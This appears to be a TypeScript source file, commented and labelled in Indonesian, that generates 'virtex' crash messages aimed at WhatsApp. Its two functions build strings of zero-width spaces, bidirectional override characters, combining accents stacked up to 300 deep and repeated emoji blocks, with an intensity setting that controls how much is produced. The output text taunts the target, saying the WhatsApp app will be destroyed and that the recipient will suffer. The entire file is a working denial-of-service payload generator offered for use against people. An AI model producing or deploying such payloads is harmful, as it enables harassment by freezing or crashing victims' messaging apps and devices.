import { ZWS, RLO, LRO, PDF, COMBINING_ACUTE } from '../types';

// SAFE UNICODE CHARACTERS (No raw emojis to prevent parsing errors)
const CHAR_SKULL_CROSSBONES = '\u2620';       // ☠
const CHAR_COLLISION = '\uD83D\uDCA5';        // 💥
const CHAR_FIRE = '\uD83D\uDD25';             // 🔥
const CHAR_SKULL = '\uD83D\uDC80';            // 💀
const CHAR_CROSS_MARK = '\u274C';             // ❌
const CHAR_CYCLONE = '\uD83C\uDF00';          // 🌀
const CHAR_WARNING = '\u26A0';                // ⚠
const CHAR_NO_ENTRY = '\u26D4';               // ⛔
const CHAR_STOP_SIGN = '\uD83D\uDED1';        // 🛑

export const generateObliteration = (intensity: number): string => {
    // Logic adapted from VIRTEX GANAS FLEXIBLE - WORLD BRAIN HTML FINAL STRIKE (FIXED)
    let result = "---[MULAI VIRTEX: PENGHANCURAN WORLD BRAIN]---" + ZWS.repeat(100) + "\n";
    
    // Create an EVEN MORE deeply stacked combining character string
    const BASE_CHAR_FOR_STACK = CHAR_SKULL_CROSSBONES;
    let deepStackedChar = BASE_CHAR_FOR_STACK;
    for (let i = 0; i < 300; i++) {
        deepStackedChar += COMBINING_ACUTE;
    }

    // "💥🔥💀❌🌀⚠⛔🛑" encoded as unicode
    const COMPLEX_EMOJI_BLOCK = CHAR_COLLISION + CHAR_FIRE + CHAR_SKULL + CHAR_CROSS_MARK + CHAR_CYCLONE + CHAR_WARNING + CHAR_NO_ENTRY + CHAR_STOP_SIGN;

    // Pola ULTIMATE VORTEX OBLITERATION PROTOCOL
    // Explicit concatenation to avoid template literal token issues
    const complexBlock = 
        RLO + ZWS.repeat(200) + 
        LRO + ZWS.repeat(200) + 
        PDF + deepStackedChar + 
        ZWS.repeat(400) +       
        COMPLEX_EMOJI_BLOCK.repeat(10) + 
        ZWS.repeat(500) +       
        RLO + COMPLEX_EMOJI_BLOCK + PDF;

    for (let i = 0; i < intensity; i++) {
        result += complexBlock;
    }

    // Broken down string to ensure safety
    result += '\n' + ZWS.repeat(100) + '---[AKHIR VIRTEX: TARGET TERHAPUS]---\n\n';
    result += '=== PROTOKOL PENGHANCURAN WORLD BRAIN DIAKTIFKAN - TARGET WHATSAPP DIHAPUS DARI EKSISTENSI! ===\n';
    result += 'APLIKASI WHATSAPP INI SUDAH TIDAK BISA BERTAHAN! TERIMA KEHANCURAN MULTI-DIMENSI ABADI!';
    
    return result;
};

export const generateGacor = (intensity: number, type: 'zws' | 'vortex' | 'combining'): string => {
    let result = '';

    if (type === 'zws') {
        // Invisible Flood
        for (let i = 0; i < intensity; i++) {
             result += ZWS;
        }
    } 
    else if (type === 'vortex') {
        // Vortex Madness
        const pattern = RLO + ZWS + LRO + ZWS + PDF + CHAR_SKULL;
        for (let i = 0; i < intensity; i++) {
            result += pattern;
        }
    } 
    else if (type === 'combining') {
        // Combining Hell
        const baseChar = 'A';
        let stacked = baseChar;
        for (let i = 0; i < 50; i++) {
            stacked += COMBINING_ACUTE;
        }
        for (let i = 0; i < intensity; i++) {
            result += stacked + ZWS;
        }
    }

    result += '\n\n=== DIBUAT OLEH VIRTEX GACOR WORLD BRAIN ===\nTargetmu akan menderita!';
    return result;
};